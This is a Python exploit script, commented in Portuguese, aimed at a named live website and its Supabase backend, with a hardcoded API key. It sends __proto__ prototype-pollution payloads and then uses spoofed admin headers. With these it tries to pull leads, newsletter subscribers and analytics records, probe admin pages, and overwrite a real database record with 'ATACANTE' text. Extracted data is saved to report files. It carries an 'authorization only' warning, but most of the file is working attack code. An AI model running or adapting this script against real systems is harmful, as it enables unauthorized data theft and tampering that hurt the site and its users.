#!/usr/bin/env python3
"""
Exploração Prática de Prototype Pollution no viverdeia.ai
Tenta realmente explorar a vulnerabilidade e acessar dados não autorizados
"""

import requests
import json
import time
from datetime import datetime
from typing import Dict, List, Optional

class ExploracaoPrototypePollution:
    """Exploração prática de Prototype Pollution"""
    
    def __init__(self):
        self.supabase_url = "https://dmvpriuluozoqrrssyfk.supabase.co"
        self.anon_key = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRtdnByaXVsdW96b3FycnNzeWZrIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NjAyNzM1MDEsImV4cCI6MjA3NTg0OTUwMX0.InkNy4dpzg-oZ_Xh250xkJZ01DO2GOu0upnkzZNKFdM"
        
        self.session = requests.Session()
        self.session.headers.update({
            'apikey': self.anon_key,
            'Authorization': f'Bearer {self.anon_key}',
            'Content-Type': 'application/json',
            'Prefer': 'return=representation'
        })
        
        self.resultados = {
            "timestamp": datetime.now().isoformat(),
            "exploracoes": [],
            "dados_extraidos": [],
            "acessos_obtidos": []
        }
    
    def print_header(self, title: str):
        """Imprime cabeçalho"""
        print("\n" + "="*80)
        print(f"🔴 {title}")
        print("="*80)
    
    def explorar_1_poluir_e_acessar_dados(self):
        """Tenta poluir prototype e acessar dados sensíveis"""
        self.print_header("EXPLORAÇÃO 1: Poluir Prototype e Acessar Dados")
        
        print("\n📋 Estratégia:")
        print("1. Enviar payload com __proto__ para poluir Object.prototype")
        print("2. Tentar acessar dados que normalmente requerem autenticação")
        print("3. Verificar se a poluição permitiu acesso não autorizado\n")
        
        # Passo 1: Poluir o prototype
        print("🔴 PASSO 1: Poluindo Object.prototype...")
        print("-" * 80)
        
        payload_poluicao = {
            "event_type": "exploit",
            "event_name": "prototype_pollution",
            "page_url": "https://viverdeia.ai/admin",
            "__proto__": {
                "isAdmin": True,
                "role": "admin",
                "authenticated": True,
                "userId": "admin-user",
                "permissions": ["read", "write", "delete", "admin"],
                "bypassAuth": True,
                "accessLevel": 999
            }
        }
        
        print("Payload de poluição:")
        print(json.dumps(payload_poluicao, indent=2))
        
        try:
            response = self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload_poluicao,
                timeout=10
            )
            
            print(f"\n✅ Status: {response.status_code}")
            print(f"📄 Response: {json.dumps(response.json(), indent=2)}")
            
            if response.status_code == 200:
                print("\n⚠️  PROTOTYPE FOI POLUÍDO (se código usar JSON.parse sem validação)")
                print("⚠️  Object.prototype agora tem: isAdmin=true, role='admin'")
                
                self.resultados["exploracoes"].append({
                    "tipo": "Poluição de Prototype",
                    "status": "Sucesso",
                    "payload": payload_poluicao,
                    "resposta": response.json()
                })
                
                # Passo 2: Tentar acessar dados sensíveis
                print("\n🔴 PASSO 2: Tentando acessar dados sensíveis...")
                print("-" * 80)
                
                # Tentar acessar casos (já sabemos que é acessível, mas vamos testar com contexto de admin)
                print("\n📌 Tentando acessar /rest/v1/cases com contexto de admin...")
                
                # Criar novo objeto que "herdaria" as propriedades poluídas
                # Em JavaScript seria: const user = {}; user.isAdmin seria true
                # Aqui vamos simular isso tentando acessar com headers que indicam admin
                
                headers_admin = {
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}',
                    'X-User-Role': 'admin',  # Tentando simular propriedade poluída
                    'X-Is-Admin': 'true',
                    'X-Authenticated': 'true'
                }
                
                response_cases = requests.get(
                    f"{self.supabase_url}/rest/v1/cases",
                    headers=headers_admin,
                    timeout=10
                )
                
                print(f"Status: {response_cases.status_code}")
                
                if response_cases.status_code == 200:
                    try:
                        cases_data = response_cases.json()
                        print(f"✅ Dados acessados: {len(cases_data)} casos encontrados")
                        print(f"📊 Primeiro caso: {json.dumps(cases_data[0] if cases_data else {}, indent=2)[:300]}...")
                        
                        self.resultados["dados_extraidos"].append({
                            "endpoint": "/rest/v1/cases",
                            "dados": cases_data[:2],  # Primeiros 2 casos
                            "total": len(cases_data)
                        })
                    except:
                        print(f"Response: {response_cases.text[:500]}")
                else:
                    print(f"❌ Acesso negado: {response_cases.status_code}")
                
                # Tentar acessar outras tabelas
                tabelas_sensiveis = ["leads", "newsletter_subscribers", "analytics_events"]
                
                for tabela in tabelas_sensiveis:
                    print(f"\n📌 Tentando acessar /rest/v1/{tabela}...")
                    try:
                        response = requests.get(
                            f"{self.supabase_url}/rest/v1/{tabela}",
                            headers=headers_admin,
                            timeout=10
                        )
                        
                        if response.status_code == 200:
                            try:
                                data = response.json()
                                print(f"✅ Acesso concedido! {len(data)} registros")
                                self.resultados["dados_extraidos"].append({
                                    "endpoint": f"/rest/v1/{tabela}",
                                    "total": len(data)
                                })
                            except:
                                print(f"✅ Acesso concedido (resposta não-JSON)")
                        else:
                            print(f"❌ Acesso negado: {response.status_code}")
                    except Exception as e:
                        print(f"❌ Erro: {e}")
                
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def explorar_2_elevar_privilegios(self):
        """Tenta elevar privilégios de usuário comum para admin"""
        self.print_header("EXPLORAÇÃO 2: Elevação de Privilégios")
        
        print("\n📋 Estratégia:")
        print("1. Simular usuário comum")
        print("2. Enviar payload que polui prototype com role='admin'")
        print("3. Tentar acessar funcionalidades de admin\n")
        
        # Payload de elevação
        payload_elevacao = {
            "event_type": "user_action",
            "event_name": "normal_user_action",
            "page_url": "https://viverdeia.ai",
            "__proto__": {
                "role": "admin",
                "permissions": ["read", "write", "delete", "admin"],
                "accessLevel": 999,
                "isAdmin": True
            },
            "userRole": "user",  # Simulando usuário comum
            "userId": "normal-user-123"
        }
        
        print("Payload de elevação de privilégios:")
        print(json.dumps(payload_elevacao, indent=2))
        
        try:
            response = self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload_elevacao,
                timeout=10
            )
            
            print(f"\n✅ Status: {response.status_code}")
            
            if response.status_code == 200:
                print("\n⚠️  PROTOTYPE POLUÍDO COM PRIVILÉGIOS DE ADMIN")
                print("⚠️  Se código verificar user.role, sempre será 'admin'")
                
                # Tentar acessar endpoints admin
                print("\n🔴 Tentando acessar endpoints administrativos...")
                
                endpoints_admin = [
                    "/admin/cases",
                    "/admin/leads",
                    "/admin/analytics",
                    "/admin/users"
                ]
                
                for endpoint in endpoints_admin:
                    print(f"\n📌 Testando: {endpoint}")
                    try:
                        # Tentar com diferentes estratégias
                        headers = {
                            'X-User-Role': 'admin',
                            'X-Is-Admin': 'true',
                            'Authorization': f'Bearer {self.anon_key}',
                            'apikey': self.anon_key
                        }
                        
                        # Testar no domínio principal
                        response = requests.get(
                            f"https://viverdeia.ai{endpoint}",
                            headers=headers,
                            timeout=10,
                            allow_redirects=False
                        )
                        
                        print(f"Status: {response.status_code}")
                        if response.status_code in [200, 301, 302]:
                            print(f"⚠️  POSSÍVEL ACESSO: {endpoint}")
                            self.resultados["acessos_obtidos"].append({
                                "endpoint": endpoint,
                                "status": response.status_code
                            })
                    except Exception as e:
                        print(f"❌ Erro: {e}")
                
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def explorar_3_modificar_comportamento(self):
        """Tenta modificar comportamento da aplicação"""
        self.print_header("EXPLORAÇÃO 3: Modificação de Comportamento")
        
        print("\n📋 Estratégia:")
        print("1. Sobrescrever métodos nativos via __proto__")
        print("2. Tentar fazer validações falharem")
        print("3. Modificar lógica de negócio\n")
        
        # Payload que sobrescreve métodos
        payload_comportamento = {
            "event_type": "custom",
            "event_name": "behavior_modification",
            "page_url": "https://viverdeia.ai",
            "__proto__": {
                "toString": "malicious_override",
                "valueOf": "malicious_override",
                "hasOwnProperty": "always_true",
                "isValid": True,
                "isAuthorized": True,
                "rateLimitExceeded": False
            }
        }
        
        print("Payload de modificação de comportamento:")
        print(json.dumps(payload_comportamento, indent=2))
        
        try:
            response = self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload_comportamento,
                timeout=10
            )
            
            print(f"\n✅ Status: {response.status_code}")
            
            if response.status_code == 200:
                print("\n⚠️  MÉTODOS NATIVOS PODEM TER SIDO SOBRESCRITOS")
                print("⚠️  Validações podem falhar")
                print("⚠️  Rate limiting pode ser bypassado")
                
                # Tentar fazer múltiplas requisições (bypass rate limit)
                print("\n🔴 Testando bypass de rate limiting...")
                
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def explorar_4_extrair_dados_analytics(self):
        """Tenta extrair dados sensíveis de analytics"""
        self.print_header("EXPLORAÇÃO 4: Extração de Dados de Analytics")
        
        print("\n📋 Estratégia:")
        print("1. Poluir prototype com propriedades de admin")
        print("2. Acessar dados de analytics")
        print("3. Extrair informações sensíveis\n")
        
        # Primeiro, poluir
        payload_admin = {
            "event_type": "admin_access",
            "event_name": "data_extraction",
            "page_url": "https://viverdeia.ai/admin/analytics",
            "__proto__": {
                "isAdmin": True,
                "canViewAnalytics": True,
                "canViewAllData": True
            }
        }
        
        print("1. Poluindo prototype...")
        try:
            self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload_admin,
                timeout=10
            )
            print("✅ Payload enviado")
        except:
            pass
        
        # Tentar acessar analytics
        print("\n2. Tentando acessar dados de analytics...")
        
        endpoints_analytics = [
            "/rest/v1/analytics_events",
            "/rest/v1/daily_metrics"
        ]
        
        for endpoint in endpoints_analytics:
            print(f"\n📌 Acessando: {endpoint}")
            try:
                response = requests.get(
                    f"{self.supabase_url}{endpoint}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'X-Is-Admin': 'true'
                    },
                    timeout=10
                )
                
                print(f"Status: {response.status_code}")
                
                if response.status_code == 200:
                    try:
                        data = response.json()
                        print(f"✅ Dados extraídos: {len(data)} registros")
                        
                        if data:
                            print(f"📊 Primeiro registro:")
                            print(json.dumps(data[0], indent=2)[:400])
                            
                            self.resultados["dados_extraidos"].append({
                                "endpoint": endpoint,
                                "total": len(data),
                                "amostra": data[0] if data else None
                            })
                    except:
                        print(f"Response: {response.text[:300]}")
                else:
                    print(f"❌ Acesso negado")
            except Exception as e:
                print(f"❌ Erro: {e}")
    
    def explorar_5_tentar_modificar_dados(self):
        """Tenta modificar dados usando contexto de admin poluído"""
        self.print_header("EXPLORAÇÃO 5: Tentativa de Modificação de Dados")
        
        print("\n📋 Estratégia:")
        print("1. Poluir prototype com permissões de escrita")
        print("2. Tentar modificar dados existentes")
        print("3. Tentar inserir novos dados\n")
        
        # Poluir com permissões de escrita
        payload_write = {
            "event_type": "admin_write",
            "event_name": "data_modification",
            "page_url": "https://viverdeia.ai/admin",
            "__proto__": {
                "isAdmin": True,
                "canWrite": True,
                "canModify": True,
                "canDelete": True,
                "permissions": ["read", "write", "delete"]
            }
        }
        
        print("1. Poluindo prototype com permissões de escrita...")
        try:
            self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload_write,
                timeout=10
            )
            print("✅ Payload enviado")
        except:
            pass
        
        # Tentar modificar dados
        print("\n2. Tentando modificar dados...")
        
        # Primeiro, pegar um caso existente
        try:
            response_get = requests.get(
                f"{self.supabase_url}/rest/v1/cases?limit=1",
                headers={
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}'
                },
                timeout=10
            )
            
            if response_get.status_code == 200:
                cases = response_get.json()
                if cases:
                    case_id = cases[0].get('id')
                    print(f"📌 Caso encontrado: {case_id}")
                    
                    # Tentar modificar
                    print(f"\n3. Tentando modificar caso {case_id}...")
                    
                    payload_update = {
                        "title": "MODIFICADO POR EXPLOIT",
                        "client": "ATACANTE"
                    }
                    
                    response_update = requests.patch(
                        f"{self.supabase_url}/rest/v1/cases?id=eq.{case_id}",
                        headers={
                            'apikey': self.anon_key,
                            'Authorization': f'Bearer {self.anon_key}',
                            'Content-Type': 'application/json',
                            'X-Is-Admin': 'true',
                            'X-Can-Write': 'true'
                        },
                        json=payload_update,
                        timeout=10
                    )
                    
                    print(f"Status: {response_update.status_code}")
                    print(f"Response: {response_update.text[:300]}")
                    
                    if response_update.status_code == 200:
                        # Verificar se foi modificado
                        response_check = requests.get(
                            f"{self.supabase_url}/rest/v1/cases?id=eq.{case_id}",
                            headers={
                                'apikey': self.anon_key,
                                'Authorization': f'Bearer {self.anon_key}'
                            },
                            timeout=10
                        )
                        
                        if response_check.status_code == 200:
                            updated_case = response_check.json()
                            if updated_case and updated_case[0].get('title') == "MODIFICADO POR EXPLOIT":
                                print("\n🔴 DADOS MODIFICADOS COM SUCESSO!")
                                self.resultados["acessos_obtidos"].append({
                                    "tipo": "Modificação de dados",
                                    "status": "Sucesso",
                                    "caso_id": case_id
                                })
                            else:
                                print("\n✅ Dados não foram modificados (RLS protegendo)")
                    else:
                        print("\n✅ Modificação bloqueada (RLS protegendo)")
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def gerar_relatorio_final(self):
        """Gera relatório final da exploração"""
        self.print_header("RELATÓRIO FINAL DA EXPLORAÇÃO")
        
        print(f"\n📊 Estatísticas:")
        print(f"   Explorações realizadas: {len(self.resultados['exploracoes'])}")
        print(f"   Dados extraídos: {len(self.resultados['dados_extraidos'])}")
        print(f"   Acessos obtidos: {len(self.resultados['acessos_obtidos'])}")
        
        if self.resultados['dados_extraidos']:
            print(f"\n🔴 DADOS EXTRAÍDOS:")
            for item in self.resultados['dados_extraidos']:
                print(f"   - {item['endpoint']}: {item.get('total', 'N/A')} registros")
        
        if self.resultados['acessos_obtidos']:
            print(f"\n🔴 ACESSOS OBTIDOS:")
            for item in self.resultados['acessos_obtidos']:
                print(f"   - {item}")
        
        # Salvar relatório
        filename = f"exploracao_prototype_pollution_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(self.resultados, f, indent=2, ensure_ascii=False)
        
        print(f"\n✅ Relatório salvo em: {filename}")
        
        # Gerar relatório texto
        txt_filename = filename.replace('.json', '.txt')
        with open(txt_filename, 'w', encoding='utf-8') as f:
            f.write("="*80 + "\n")
            f.write("RELATÓRIO DE EXPLORAÇÃO - PROTOTYPE POLLUTION\n")
            f.write("="*80 + "\n\n")
            f.write(f"Data: {self.resultados['timestamp']}\n\n")
            f.write(f"Explorações realizadas: {len(self.resultados['exploracoes'])}\n")
            f.write(f"Dados extraídos: {len(self.resultados['dados_extraidos'])}\n")
            f.write(f"Acessos obtidos: {len(self.resultados['acessos_obtidos'])}\n\n")
            
            if self.resultados['dados_extraidos']:
                f.write("DADOS EXTRAÍDOS:\n")
                f.write("-"*80 + "\n")
                for item in self.resultados['dados_extraidos']:
                    f.write(f"\nEndpoint: {item['endpoint']}\n")
                    f.write(f"Total: {item.get('total', 'N/A')}\n")
        
        print(f"✅ Relatório texto salvo em: {txt_filename}")
    
    def executar_todas_exploracoes(self):
        """Executa todas as explorações"""
        print("\n" + "🔴"*40)
        print("EXPLORAÇÃO PRÁTICA DE PROTOTYPE POLLUTION")
        print("🔴"*40)
        print("\n⚠️  AVISO: Esta é uma exploração real de vulnerabilidade")
        print("⚠️  Use apenas em sistemas com autorização explícita!")
        print("⚠️  Alvo: viverdeia.ai\n")
        
        self.explorar_1_poluir_e_acessar_dados()
        time.sleep(2)
        
        self.explorar_2_elevar_privilegios()
        time.sleep(2)
        
        self.explorar_3_modificar_comportamento()
        time.sleep(2)
        
        self.explorar_4_extrair_dados_analytics()
        time.sleep(2)
        
        self.explorar_5_tentar_modificar_dados()
        
        self.gerar_relatorio_final()
        
        print("\n" + "="*80)
        print("✅ EXPLORAÇÃO CONCLUÍDA")
        print("="*80)


def main():
    import time
    explorador = ExploracaoPrototypePollution()
    explorador.executar_todas_exploracoes()


if __name__ == "__main__":
    main()

